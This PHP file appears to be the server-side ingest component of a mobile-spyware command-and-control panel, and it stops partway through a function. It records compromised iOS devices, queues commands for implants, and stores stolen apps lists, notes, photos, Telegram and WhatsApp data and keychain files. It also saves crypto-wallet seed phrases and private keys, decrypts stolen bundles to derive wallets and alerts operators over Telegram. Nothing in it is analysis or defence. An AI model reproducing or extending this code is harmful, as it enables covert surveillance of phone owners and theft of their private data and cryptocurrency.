<?php
declare(strict_types=1);

require_once __DIR__ . '/CorunaParse.php';
require_once __DIR__ . '/PhotoPath.php';

/**
 * C2 直写后台 MySQL（与 admin 表结构一致）。失败只记日志，不影响回包。
 */
final class DbIngest
{
    private const SKIP_DEVICE = ['log', 'log.html', 'chain_log', 'ds_log', 'register'];

    public static function ingest(array $payload): void
    {
        try {
            self::run($payload);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'db_ingest_fail',
                'error' => $e->getMessage(),
                'channel' => $payload['channel'] ?? '',
            ]);
        }
    }

    /** @return array<string,mixed>|null */
    public static function nextCommand(string $uuid): ?array
    {
        $uuid = self::normUuid($uuid);
        if ($uuid === '') {
            return null;
        }
        try {
            $pdo = self::pdo();
            $pdo->beginTransaction();
            $st = $pdo->prepare(
                'SELECT * FROM ds_commands WHERE uuid = ? AND status = ? ORDER BY id ASC LIMIT 1 FOR UPDATE'
            );
            $st->execute([$uuid, 'pending']);
            $row = $st->fetch();
            if (!$row) {
                $pdo->commit();
                return null;
            }
            $up = $pdo->prepare('UPDATE ds_commands SET status = ?, sent_at = ?, updated_at = ? WHERE id = ?');
            $now = date('Y-m-d H:i:s');
            $up->execute(['sent', $now, $now, $row['id']]);
            $pdo->commit();
            $params = json_decode((string) $row['params_json'], true);
            return [
                'type' => (string) $row['type'],
                'command_id' => (string) $row['command_id'],
                'params' => is_array($params) ? $params : new stdClass(),
                'device' => $uuid,
            ];
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'db_cmd_fail',
                'error' => $e->getMessage(),
                'uuid' => $uuid,
            ]);
            return null;
        }
    }

    public static function findPhotoInDir(string $dir): string
    {
        foreach (['photo.jpg', 'photo.jpeg', 'photo.png', 'photo.webp', 'photo.heic', 'photo.gif', 'photo.bin'] as $name) {
            $p = rtrim($dir, '/') . '/' . $name;
            if (is_file($p)) {
                return $p;
            }
        }
        return '';
    }

    private static function run(array $payload): void
    {
        $pdo = self::pdo();
        $channel = strtolower(trim((string) ($payload['channel'] ?? '')));
        $decoded = $payload['decoded'] ?? [];
        if (!is_array($decoded)) {
            $decoded = [];
        }
        $uuid = self::resolveUuid($pdo, $decoded, $channel, (string) ($payload['ip'] ?? ''), (string) ($payload['uuid'] ?? ''));
        $ip = (string) ($payload['ip'] ?? '');
        $ua = (string) ($payload['ua'] ?? '');
        $now = self::sqlTime((string) ($payload['time'] ?? ''));
        $size = (int) ($payload['body_size'] ?? 0);
        $rawDir = (string) ($payload['raw_dir'] ?? '');
        $headers = is_array($payload['headers'] ?? null) ? $payload['headers'] : [];

        self::exec(
            $pdo,
            'INSERT INTO request_logs (method, path, channel, uuid, ip, ua, status, body_size, detail, created_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)',
            [
                (string) ($payload['method'] ?? 'POST'),
                (string) ($payload['path'] ?? '/' . $channel),
                $channel,
                $uuid,
                $ip,
                $ua,
                200,
                $size,
                self::jsonEnc(['raw_dir' => $rawDir]),
                $now,
            ]
        );

        $deviceId = null;
        $device = null;
        if ($uuid !== '' && !in_array($channel, self::SKIP_DEVICE, true)) {
            $device = self::touchDevice($pdo, $uuid, $decoded, $channel, $ip, $ua, $now, $headers);
            $deviceId = (int) $device['id'];
        }

        if ($device !== null) {
            $decoded = CorunaParse::enrichDecoded($decoded, (string) ($device['channel_name'] ?? ''));
        }

        self::exec(
            $pdo,
            'INSERT INTO events (device_id, uuid, channel, ip, ua, body_size, decoded_json, raw_dir, created_at)
             VALUES (?,?,?,?,?,?,?,?,?)',
            [$deviceId, $uuid, $channel, $ip, $ua, $size, self::jsonEnc($decoded), $rawDir, $now]
        );

        if ($deviceId) {
            self::applyChannel($pdo, $device, $channel, $decoded, $payload);
            self::refreshCounts($pdo, $deviceId);
        }
    }

    /** @param array<string,mixed> $decoded */
    private static function touchDevice(PDO $pdo, string $uuid, array $decoded, string $channel, string $ip, string $ua, string $now, array $headers = []): array
    {
        $st = $pdo->prepare('SELECT * FROM devices WHERE uuid = ? LIMIT 1');
        $st->execute([$uuid]);
        $row = $st->fetch();
        $info = self::extractInfo($decoded);

        $existingChannel = $row ? trim((string) ($row['channel_name'] ?? '')) : '';
        $channelName = $existingChannel !== '' ? $existingChannel : CorunaParse::pickChannelName($decoded, $headers);
        $channelSeed = CorunaParse::pickChannelSeed($decoded);

        if (!$row) {
            $family = $channel === 'beacon' ? 'darksword' : 'coruna';
            self::exec(
                $pdo,
                'INSERT INTO devices (uuid, uuid_raw, family, channel_name, machine, ios_version, build_version, hostname, device_name,
                    last_ip, last_ua, last_event_at, last_beacon_at, last_seen_at, info_json, created_at, updated_at)
                 VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)',
                [
                    $uuid,
                    self::displayUuid($uuid),
                    $family,
                    $channelName,
                    $info['machine'],
                    $info['ios_version'],
                    $info['build_version'],
                    $info['hostname'],
                    $info['device_name'],
                    $ip,
                    $ua,
                    $channel === 'event' ? $now : null,
                    $channel === 'beacon' ? $now : null,
                    $now,
                    self::jsonEnc(array_merge($info['extra'], $channelSeed !== '' ? ['channel_seed' => $channelSeed] : [])),
                    $now,
                    $now,
                ]
            );
            $st->execute([$uuid]);
            $row = $st->fetch();
            return $row ?: ['id' => (int) $pdo->lastInsertId(), 'uuid' => $uuid, 'family' => $family, 'channel_name' => $channelName];
        }

        $family = (string) $row['family'];
        if ($channel === 'beacon') {
            $family = 'darksword';
        }
        $seen = $row['last_seen_at'];
        $eventAt = $row['last_event_at'];
        $beaconAt = $row['last_beacon_at'];
        if ($channel === 'beacon') {
            $beaconAt = self::later($now, is_string($beaconAt) ? $beaconAt : '');
            $seen = self::later($now, is_string($seen) ? $seen : '');
        } elseif ($channel === 'event') {
            $eventAt = self::later($now, is_string($eventAt) ? $eventAt : '');
            if ($family !== 'darksword') {
                $seen = self::later($now, is_string($seen) ? $seen : '');
            }
        } else {
            $seen = self::later($now, is_string($seen) ? $seen : '');
        }

        $old = json_decode((string) $row['info_json'], true);
        $old = is_array($old) ? $old : [];
        if ($channelSeed !== '' && empty($old['channel_seed'])) {
            $old['channel_seed'] = $channelSeed;
        }
        $machine = $info['machine'] !== '' ? $info['machine'] : $row['machine'];
        $ios = $info['ios_version'] !== '' ? $info['ios_version'] : $row['ios_version'];
        $build = $info['build_version'] !== '' ? $info['build_version'] : $row['build_version'];
        $host = $info['hostname'] !== '' ? $info['hostname'] : $row['hostname'];
        $name = $info['device_name'] !== '' ? $info['device_name'] : $row['device_name'];

        $keepChannel = trim((string) ($row['channel_name'] ?? ''));
        if ($keepChannel === '') {
            $keepChannel = $channelName;
        }

        self::exec(
            $pdo,
            'UPDATE devices SET family=?, channel_name=?, machine=?, ios_version=?, build_version=?, hostname=?, device_name=?,
                last_ip=?, last_ua=?, last_event_at=?, last_beacon_at=?, last_seen_at=?, info_json=?, updated_at=?, deleted_at=NULL
             WHERE id=?',
            [
                $family,
                $keepChannel,
                $machine,
                $ios,
                $build,
                $host,
                $name,
                $ip !== '' ? $ip : $row['last_ip'],
                $ua !== '' ? $ua : $row['last_ua'],
                $eventAt,
                $beaconAt,
                $seen,
                self::jsonEnc(array_merge($old, $info['extra'])),
                $now,
                $row['id'],
            ]
        );
        $row['id'] = (int) $row['id'];
        $row['uuid'] = $uuid;
        $row['family'] = $family;
        $row['channel_name'] = $keepChannel;
        return $row;
    }

    /** @param array<string,mixed> $device */
    private static function applyChannel(PDO $pdo, array $device, string $channel, array $decoded, array $payload): void
    {
        $id = (int) $device['id'];
        if ($channel === 'a' || $channel === 'event') {
            return;
        }
        if ($channel === 'u') {
            self::upsertApps($pdo, $id, $decoded);
        } elseif ($channel === 'ub' || $channel === 'ad') {
            self::upsertCorunaUb($pdo, $id, $decoded, $channel);
        } elseif ($channel === 'us') {
            self::upsertCorunaUs($pdo, $id, $decoded);
        } elseif ($channel === 'nb') {
            $fromDb = self::ingestNbDbFiles($pdo, $id, (string) $device['uuid'], $decoded);
            if (!$fromDb) {
                self::upsertNotes($pdo, $id, $decoded);
            }
        } elseif ($channel === 't' || $channel === 'p') {
            self::upsertPhoto($pdo, $id, $decoded, $payload, $channel);
        } elseif ($channel === 'tg_t') {
            self::upsertSocial($pdo, $id, 'device_telegram', $decoded, $payload);
        } elseif ($channel === 'wp_t') {
            self::upsertSocial($pdo, $id, 'device_whatsapp', $decoded, $payload);
        } elseif ($channel === 'war') {
            self::upsertWar($pdo, $id, $decoded, (string) ($payload['raw_dir'] ?? ''));
        } elseif ($channel === 'result') {
            self::upsertResult($pdo, $device, $decoded, $payload);
        }
    }

    /** @param array<string,mixed> $decoded */
    private static function upsertSocial(PDO $pdo, int $deviceId, string $table, array $decoded, array $payload): void
    {
        $rawDirOrig = (string) ($payload['raw_dir'] ?? '');
        $rawDirStore = self::normalizeStoredPath($rawDirOrig);
        $bytes = (int) ($payload['body_size'] ?? 0);
        $md5 = md5((string) ($payload['raw_md5'] ?? ''));
        if ($md5 === md5('')) {
            $rawFile = $rawDirOrig !== '' ? rtrim(str_replace('\\', '/', $rawDirOrig), '/') . '/body.raw' : '';
            if ($rawFile !== '' && is_file($rawFile)) {
                $md5 = md5_file($rawFile) ?: '';
            }
        }
        if ($md5 === '' || $md5 === md5('')) {
            $md5 = md5(self::jsonEnc($decoded));
        }
        $channel = (string) ($payload['channel'] ?? '');
        $snippet = CorunaParse::socialSnippet($channel, $decoded);
        $extra = CorunaParse::socialShrink($decoded);
        $meta = CorunaParse::socialMeta($channel, $decoded);
        $now = date('Y-m-d H:i:s');
        $chName = '';
        $stCh = $pdo->prepare('SELECT channel_name FROM devices WHERE id=? LIMIT 1');
        $stCh->execute([$deviceId]);
        $chName = trim((string) ($stCh->fetchColumn() ?: ''));

        $oldMd5 = null;
        $prev = $pdo->prepare("SELECT md5 FROM {$table} WHERE device_id=? LIMIT 1");
        $prev->execute([$deviceId]);
        $oldRow = $prev->fetch(PDO::FETCH_ASSOC);
        if ($oldRow) {
            $oldMd5 = (string) ($oldRow['md5'] ?? '');
        }

        $isWa = $table === 'device_whatsapp';
        if ($isWa) {
            self::exec(
                $pdo,
                "INSERT INTO {$table} (device_id, channel_name, user_id, nickname, has_db, has_state, has_key, device_key, md5, bytes, file_path, snippet, extra_json, created_at, updated_at)
                 VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
                 ON DUPLICATE KEY UPDATE channel_name=VALUES(channel_name), user_id=VALUES(user_id), nickname=VALUES(nickname),
                    has_db=VALUES(has_db), has_state=VALUES(has_state), has_key=VALUES(has_key), device_key=VALUES(device_key),
                    md5=VALUES(md5), bytes=VALUES(bytes), file_path=VALUES(file_path), snippet=VALUES(snippet),
                    extra_json=VALUES(extra_json), updated_at=VALUES(updated_at)",
                [
                    $deviceId,
                    $chName,
                    $meta['user_id'],
                    $meta['nickname'] ?? '',
                    $meta['has_db'],
                    $meta['has_state'],
                    $meta['has_key'] ?? 0,
                    $meta['device_key'],
                    $md5,
                    $bytes,
                    $rawDirStore,
                    $snippet,
                    self::jsonEnc($extra),
                    $now,
                    $now,
                ]
            );
        } else {
            self::exec(
                $pdo,
                "INSERT INTO {$table} (device_id, channel_name, user_id, has_db, has_state, device_key, md5, bytes, file_path, snippet, extra_json, created_at, updated_at)
                 VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)
                 ON DUPLICATE KEY UPDATE channel_name=VALUES(channel_name), user_id=VALUES(user_id), has_db=VALUES(has_db),
                    has_state=VALUES(has_state), device_key=VALUES(device_key), md5=VALUES(md5), bytes=VALUES(bytes),
                    file_path=VALUES(file_path), snippet=VALUES(snippet), extra_json=VALUES(extra_json), updated_at=VALUES(updated_at)",
                [
                    $deviceId,
                    $chName,
                    $meta['user_id'],
                    $meta['has_db'],
                    $meta['has_state'],
                    $meta['device_key'],
                    $md5,
                    $bytes,
                    $rawDirStore,
                    $snippet,
                    self::jsonEnc($extra),
                    $now,
                    $now,
                ]
            );
        }
        self::channelTelegramSocial($pdo, $deviceId, $channel, $decoded, $md5, $oldMd5);
    }

    /** @param list<array<string,mixed>> $items */
    private static function channelTelegramUb(PDO $pdo, int $deviceId, array $items, string $source): void
    {
        $path = __DIR__ . '/ChannelTelegramNotify.php';
        if (!is_file($path)) {
            return;
        }
        require_once $path;
        try {
            ChannelTelegramNotify::afterUb($pdo, $deviceId, $items, $source);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'channel' => 'ub',
            ]);
        }
    }

    private static function channelTelegramSocial(
        PDO $pdo,
        int $deviceId,
        string $channel,
        array $decoded,
        string $newMd5,
        ?string $oldMd5,
    ): void {
        if (!in_array($channel, ['tg_t', 'wp_t'], true)) {
            return;
        }
        $path = __DIR__ . '/ChannelTelegramNotify.php';
        if (!is_file($path)) {
            return;
        }
        require_once $path;
        try {
            ChannelTelegramNotify::afterSocial($pdo, $deviceId, $channel, $decoded, $newMd5, $oldMd5);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'channel' => $channel,
            ]);
        }
    }

    private static function upsertApps(PDO $pdo, int $deviceId, array $decoded, bool $insertOnly = false): void
    {
        $apps = CorunaParse::appList($decoded);
        if ($apps === []) {
            return;
        }
        $now = date('Y-m-d H:i:s');
        foreach ($apps as $app) {
            $bundle = (string) $app['bundleId'];
            $name = (string) ($app['name'] ?? '');
            $appUuid = (string) ($app['uuid'] ?? $app['container'] ?? '');
            $st = $pdo->prepare('SELECT id, name FROM device_apps WHERE device_id=? AND bundle_id=? LIMIT 1');
            $st->execute([$deviceId, $bundle]);
            $ex = $st->fetch();
            if ($ex) {
                if ($insertOnly) {
                    continue;
                }
                $existing = (string) ($ex['name'] ?? '');
                $store = $name;
                if ($name === '' || $name === $bundle) {
                    if ($existing !== '' && $existing !== $bundle) {
                        $store = $existing;
                    }
                }
                self::exec(
                    $pdo,
                    'UPDATE device_apps SET name=?, app_uuid=?, extra_json=?, updated_at=? WHERE id=?',
                    [$store, $appUuid, self::jsonEnc($app), $now, $ex['id']]
                );
            } else {
                self::exec(
                    $pdo,
                    'INSERT INTO device_apps (device_id, bundle_id, name, app_uuid, extra_json, created_at, updated_at)
                     VALUES (?,?,?,?,?,?,?)',
                    [$deviceId, $bundle, $name, $appUuid, self::jsonEnc($app), $now, $now]
                );
            }
        }
    }

    private static function upsertWallets(PDO $pdo, int $deviceId, array $decoded, string $source): void
    {
        foreach (self::walletItems($decoded) as $item) {
            $name = (string) ($item['wallet_name'] ?? $item['name'] ?? $item['wallet'] ?? 'unknown');
            $addr = (string) ($item['address'] ?? $item['addr'] ?? '');
            $wid = self::saveWallet($pdo, $deviceId, $name, $addr, $item, $source);
            self::maybeSecret($pdo, $deviceId, $wid, $name, $addr, $item, $source);
        }
    }

    private static function upsertSecrets(PDO $pdo, int $deviceId, array $decoded, string $source): void
    {
        $items = self::walletItems($decoded);
        if ($items === []) {
            $items = [$decoded];
        }
        foreach ($items as $item) {
            $name = (string) ($item['wallet_name'] ?? $item['name'] ?? '');
            $addr = (string) ($item['address'] ?? $item['addr'] ?? '');
            self::maybeSecret($pdo, $deviceId, null, $name, $addr, $item, $source);
        }
    }

    /** @param array<string,mixed> $item */
    private static function saveWallet(PDO $pdo, int $deviceId, string $name, string $addr, array $item, string $source): int
    {
        if ($source === 'war' && trim($addr) === '') {
            return 0;
        }
        $now = date('Y-m-d H:i:s');
        $st = $pdo->prepare('SELECT id, balance, symbol FROM device_wallets WHERE device_id=? AND wallet_name=? AND address=? LIMIT 1');
        $st->execute([$deviceId, $name, $addr]);
        $ex = $st->fetch();
        $balance = isset($item['balance']) || isset($item['amount']) ? (string) ($item['balance'] ?? $item['amount']) : ($ex['balance'] ?? '');
        $symbol = isset($item['symbol']) || isset($item['coin']) ? (string) ($item['symbol'] ?? $item['coin']) : ($ex['symbol'] ?? '');
        if ($ex) {
            self::exec(
                $pdo,
                'UPDATE device_wallets SET balance=?, symbol=?, source=?, extra_json=?, updated_at=? WHERE id=?',
                [$balance, $symbol, $source, self::jsonEnc($item), $now, $ex['id']]
            );
            return (int) $ex['id'];
        }
        self::exec(
            $pdo,
            'INSERT INTO device_wallets (device_id, wallet_name, address, balance, symbol, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?)',
            [$deviceId, $name, $addr, $balance, $symbol, $source, self::jsonEnc($item), $now, $now]
        );
        return (int) $pdo->lastInsertId();
    }

    /** @param array<string,mixed> $item */
    private static function maybeSecret(PDO $pdo, int $deviceId, ?int $walletId, string $name, string $addr, array $item, string $source): void
    {
        $mnemonic = (string) ($item['mnemonic'] ?? $item['seed'] ?? $item['encMnemonic'] ?? '');
        $pk = (string) ($item['private_key'] ?? $item['privateKey'] ?? $item['priv'] ?? '');
        if ($mnemonic === '' && $pk === '') {
            return;
        }
        $now = date('Y-m-d H:i:s');
        if ($mnemonic !== '') {
            $st = $pdo->prepare('SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND mnemonic=? LIMIT 1');
            $st->execute([$deviceId, $name, $mnemonic]);
            if ($st->fetch()) {
                return;
            }
        }
        if ($pk !== '') {
            $st = $pdo->prepare('SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND private_key=? LIMIT 1');
            $st->execute([$deviceId, $name, $pk]);
            if ($st->fetch()) {
                return;
            }
        }
        self::exec(
            $pdo,
            'INSERT INTO device_wallet_secrets (device_id, wallet_id, wallet_name, address, mnemonic, private_key, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)',
            [$deviceId, $walletId, $name, $addr, $mnemonic, $pk, $source, self::jsonEnc($item), $now, $now]
        );
    }

    /** @return list<array<string,mixed>> */
    private static function walletItems(array $decoded): array
    {
        foreach (['wallets', 'list', 'items', 'data', 'accounts'] as $key) {
            if (!isset($decoded[$key]) || !is_array($decoded[$key])) {
                continue;
            }
            $arr = $decoded[$key];
            if ($arr !== [] && array_is_list($arr)) {
                return $arr;
            }
            $out = [];
            foreach ($arr as $name => $val) {
                if (is_array($val)) {
                    $val['wallet_name'] = $val['wallet_name'] ?? (string) $name;
                    $out[] = $val;
                }
            }
            if ($out !== []) {
                return $out;
            }
        }
        if (isset($decoded['address']) || isset($decoded['mnemonic']) || isset($decoded['private_key'])) {
            return [$decoded];
        }
        return [];
    }

    private static function upsertNotes(PDO $pdo, int $deviceId, array $decoded): void
    {
        $list = $decoded['list'] ?? $decoded['notes'] ?? [];
        if (!is_array($list)) {
            return;
        }
        $now = date('Y-m-d H:i:s');
        foreach ($list as $note) {
            if (!is_array($note)) {
                continue;
            }
            $key = (string) ($note['id'] ?? $note['Z_PK'] ?? md5((string) ($note['title'] ?? '') . (string) ($note['snippet'] ?? '')));
            if ($key === '') {
                continue;
            }
            $title = (string) ($note['title'] ?? $note['ZTITLE1'] ?? '');
            $snippet = (string) ($note['snippet'] ?? $note['ZSNIPPET'] ?? '');
            $mod = (string) ($note['mod'] ?? $note['ZMODIFICATIONDATE1'] ?? '');
            $st = $pdo->prepare('SELECT id, title, snippet FROM device_notes WHERE device_id=? AND note_key=? LIMIT 1');
            $st->execute([$deviceId, $key]);
            $ex = $st->fetch();
            if ($ex && (string) ($ex['title'] ?? '') === $title && (string) ($ex['snippet'] ?? '') === $snippet) {
                continue;
            }
            if ($ex) {
                self::exec(
                    $pdo,
                    'UPDATE device_notes SET title=?, snippet=?, mod_at=?, extra_json=?, updated_at=? WHERE id=?',
                    [$title, $snippet, $mod, self::jsonEnc($note), $now, $ex['id']]
                );
            } else {
                self::exec(
                    $pdo,
                    'INSERT INTO device_notes (device_id, note_key, title, snippet, mod_at, extra_json, created_at, updated_at)
                     VALUES (?,?,?,?,?,?,?,?)',
                    [$deviceId, $key, $title, $snippet, $mod, self::jsonEnc($note), $now, $now]
                );
            }
        }
    }

    private static function upsertPhoto(PDO $pdo, int $deviceId, array $decoded, array $payload, string $source): void
    {
        $abs = (string) ($payload['photo_path'] ?? '');
        if ($abs === '' || !is_file($abs) || !PhotoPath::isDecrypted($abs)) {
            return;
        }
        $store = PhotoPath::toPublic($abs);
        $filename = (string) ($payload['filename'] ?? $decoded['filename'] ?? basename($abs));
        $md5 = (string) ($payload['md5'] ?? $decoded['md5'] ?? md5_file($abs) ?: '');
        if ($md5 !== '') {
            $st = $pdo->prepare('SELECT id FROM device_photos WHERE device_id=? AND md5=? LIMIT 1');
            $st->execute([$deviceId, $md5]);
            if ($st->fetch()) {
                return;
            }
        }
        $st = $pdo->prepare('SELECT id FROM device_photos WHERE file_path=? LIMIT 1');
        $st->execute([$store]);
        if ($st->fetch()) {
            return;
        }
        self::exec(
            $pdo,
            'INSERT INTO device_photos (device_id, filename, file_path, md5, seq, source, bytes, created_at)
             VALUES (?,?,?,?,?,?,?,?)',
            [
                $deviceId,
                $filename,
                $store,
                $md5,
                (string) ($payload['seq'] ?? $decoded['seq'] ?? $decoded['idx'] ?? ''),
                $source,
                (int) filesize($abs),
                date('Y-m-d H:i:s'),
            ]
        );
    }

    /** @return array<string,mixed>|null */
    private static function findByIp(PDO $pdo, string $ip): ?array
    {
        $ip = trim($ip);
        if ($ip === '') {
            return null;
        }
        $st = $pdo->prepare(
            "SELECT * FROM devices WHERE last_ip = ? ORDER BY (family = 'coruna') DESC, last_seen_at DESC LIMIT 1"
        );
        $st->execute([$ip]);
        $row = $st->fetch();
        return $row ?: null;
    }

    private static function upsertWar(PDO $pdo, int $deviceId, array $decoded, string $rawDir = ''): void
    {
        self::saveWallet($pdo, $deviceId, 'keychain', '', $decoded, 'war');
        $sandbox = $decoded['sandbox'] ?? [];
        if (is_array($sandbox)) {
            foreach ($sandbox as $name => $files) {
                self::saveWallet(
                    $pdo,
                    $deviceId,
                    (string) $name,
                    '',
                    ['files' => is_array($files) ? array_keys($files) : $files],
                    'war'
                );
            }
        }
        self::decryptWarBundle($pdo, $deviceId, $decoded, $rawDir);
    }

    /** @param array<string,mixed> $decoded */
    private static function decryptWarBundle(PDO $pdo, int $deviceId, array $decoded, string $rawDir): void
    {
        if ($decoded === [] || $rawDir === '' || !is_dir($rawDir)) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'war_decrypt_skip',
                'reason' => 'empty decoded or invalid raw_dir',
                'device_id' => $deviceId,
                'dir' => $rawDir,
            ]);
            return;
        }
        try {
            $boot = self::loadWarLib();
            if ($boot === null) {
                Logger::logRequest([
                    'time' => date('c'),
                    'type' => 'war_decrypt_skip',
                    'reason' => 'bootstrap not found',
                    'device_id' => $deviceId,
                    'dir' => $rawDir,
                    'tried' => self::warBootstrapCandidates(),
                ]);
                return;
            }
            $result = \WarLib\WarDecrypt::processBundle($decoded, $rawDir, $pdo, $deviceId);
            if ($result === null) {
                Logger::logRequest([
                    'time' => date('c'),
                    'type' => 'war_decrypt_fail',
                    'reason' => 'processBundle returned null',
                    'device_id' => $deviceId,
                    'dir' => $rawDir,
                    'bootstrap' => $boot,
                ]);
            } else {
                self::deriveWarWallets($pdo, $deviceId, (string) ($result['path'] ?? ''));
            }
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'war_decrypt_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'dir' => $rawDir,
            ]);
        }
    }

    private static function deriveWarWallets(PDO $pdo, int $deviceId, string $decryptedJsonPath = ''): void
    {
        $deriver = self::walletDeriverPath();
        if ($deriver === null) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'wallet_derive_skip',
                'reason' => 'WalletDeriver.php not found',
                'device_id' => $deviceId,
            ]);
            self::warTelegramNotify($pdo, $deviceId);
            return;
        }
        require_once $deriver;
        try {
            $st = $pdo->prepare('SELECT family FROM devices WHERE id=? LIMIT 1');
            $st->execute([$deviceId]);
            $family = (string) ($st->fetchColumn() ?: '');
            if ($decryptedJsonPath !== '' && is_file($decryptedJsonPath)) {
                \WarLib\WalletDeriver::deriveFromDecryptedFile($pdo, $deviceId, $family, $decryptedJsonPath);
            } else {
                \WarLib\WalletDeriver::derivePending($pdo, $deviceId, $family);
            }
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'wallet_derive_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
            ]);
        }
        self::warTelegramNotify($pdo, $deviceId);
    }

    private static function walletDeriverPath(): ?string
    {
        $candidates = [];
        if (defined('SERVER_ROOT')) {
            $candidates[] = rtrim((string) SERVER_ROOT, '/') . '/lib/war/WalletDeriver.php';
        }
        $candidates[] = __DIR__ . '/war/WalletDeriver.php';
        $candidates[] = dirname(__DIR__, 3) . '/lib/war/WalletDeriver.php';
        foreach ($candidates as $path) {
            if (is_file($path)) {
                return $path;
            }
        }
        return null;
    }

    private static function warTelegramNotify(PDO $pdo, int $deviceId): void
    {
        $notify = __DIR__ . '/WalletTelegramNotify.php';
        if (!is_file($notify)) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_skip',
                'reason' => 'WalletTelegramNotify.php missing',
                'device_id' => $deviceId,
            ]);
            return;
        }
        require_once $notify;
        require_once __DIR__ . '/IpGeo.php';
        try {
            WalletTelegramNotify::notifyDevice($pdo, $deviceId);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'tg_notify_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
            ]);
        }
    }

    private static function loadWarLib(): ?string
    {
        $locate = __DIR__ . '/war/locate.php';
        if (!is_file($locate)) {
            $locate = dirname(__DIR__, 3) . '/lib/war/locate.php';
        }
        if (is_file($locate)) {
            require_once $locate;
            $boot = war_load_lib(__DIR__);
            if ($boot !== null) {
                return $boot === 'loaded' ? 'loaded' : $boot;
            }
        }
        foreach (self::warBootstrapCandidates() as $boot) {
            if (!is_file($boot)) {
                continue;
            }
            require_once $boot;
            if (class_exists(\WarLib\WarDecrypt::class, false)) {
                return $boot;
            }
        }
        return null;
    }

    /** @return list<string> */
    private static function warBootstrapCandidates(): array
    {
        $out = [__DIR__ . '/war/bootstrap.php'];
        $dir = __DIR__;
        for ($i = 0; $i < 10; $i++) {
            $out[] = $dir . '/lib/war/bootstrap.php';
            $out[] = $dir . '/war/bootstrap.php';
            $parent = dirname($dir);
            if ($parent === $dir) {
                break;
            }
            $dir = $parent;
        }
        return array_values(array_unique($out));
    }

    /** @param array<string,mixed> $device */
    private static function upsertResult(PDO $pdo, array $device, array $decoded, array $payload): void
    {
        $cmdId = (string) ($decoded['command_id'] ?? $payload['command_id'] ?? '');
        $now = date('Y-m-d H:i:s');
        self::exec(
            $pdo,
            'INSERT INTO ds_results (device_id, uuid, command_id, filename, category, chunk_index, total_chunks, file_path, body_json, created_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)',
            [
                (int) $device['id'],
                (string) $device['uuid'],
                $cmdId,
                (string) ($decoded['filename'] ?? ''),
                (string) ($decoded['category'] ?? ''),
                $decoded['chunk_index'] ?? null,
                $decoded['total_chunks'] ?? null,
                (string) ($payload['file_path'] ?? ''),
                self::jsonEnc($decoded),
                $now,
            ]
        );
        if ($cmdId !== '') {
            self::exec(
                $pdo,
                'UPDATE ds_commands SET status=?, done_at=?, updated_at=? WHERE command_id=?',
                ['done', $now, $now, $cmdId]
            );
        }
        $filename = (string) ($decoded['filename'] ?? '');
        $category = (string) ($decoded['category'] ?? '');
        $kind = CorunaParse::resultKind($filename, $category);
        if ($kind === 'apps') {
            $inner = CorunaParse::decodeResultData($decoded, (string) ($payload['raw_dir'] ?? ''));
            if ($inner !== []) {
                self::upsertApps($pdo, (int) $device['id'], $inner, true);
            }
        } elseif ($kind === 'photos') {
            self::ingestResultPhoto($pdo, $device, $decoded, $payload, $filename);
        } elseif ($kind === 'notes') {
            self::ingestResultMemo($pdo, $device, $decoded, $payload, $filename);
        }
    }

    /** @param array<string,mixed> $device */
    private static function ingestResultPhoto(PDO $pdo, array $device, array $decoded, array $payload, string $filename): void
    {
        $bytes = CorunaParse::resultBinary($decoded, (string) ($payload['raw_dir'] ?? ''));
        $bytes = self::assembleResultChunks($decoded, $filename, $bytes);
        if ($bytes === '' || !PhotoPath::isImageBytes($bytes)) {
            return;
        }
        $md5 = md5($bytes);
        $st = $pdo->prepare('SELECT id FROM device_photos WHERE device_id=? AND md5=? LIMIT 1');
        $st->execute([(int) $device['id'], $md5]);
        if ($st->fetch()) {
            return;
        }
        $bundleId = basename(rtrim((string) ($payload['raw_dir'] ?? ''), '/\\'));
        if ($bundleId === '') {
            $bundleId = (string) ($decoded['command_id'] ?? 'photo') . '_' . substr($md5, 0, 8);
        }
        $abs = PhotoPath::storeIncoming($bytes, $filename, $bundleId);
        if ($abs === '') {
            return;
        }
        self::upsertPhoto($pdo, (int) $device['id'], $decoded, [
            'photo_path' => $abs,
            'filename' => $filename,
            'md5' => $md5,
        ], 'result');
    }

    /** @param array<string,mixed> $device */
    private static function ingestResultMemo(PDO $pdo, array $device, array $decoded, array $payload, string $filename): void
    {
        $fn = basename(str_replace('\\', '/', $filename));
        $stage = self::memoStageDir((string) $device['uuid']);
        if (preg_match('/^(NoteStore|notes)\.sqlite(-wal|-shm)?$/i', $fn)) {
            $bytes = CorunaParse::resultBinary($decoded, (string) ($payload['raw_dir'] ?? ''));
            $bytes = self::assembleResultChunks($decoded, $filename, $bytes);
            if ($bytes === '') {
                return;
            }
            file_put_contents($stage . '/' . $fn, $bytes);
        }
        $db = $stage . '/NoteStore.sqlite';
        if (!is_file($db)) {
            $db = $stage . '/notes.sqlite';
        }
        if (!is_file($db)) {
            return;
        }
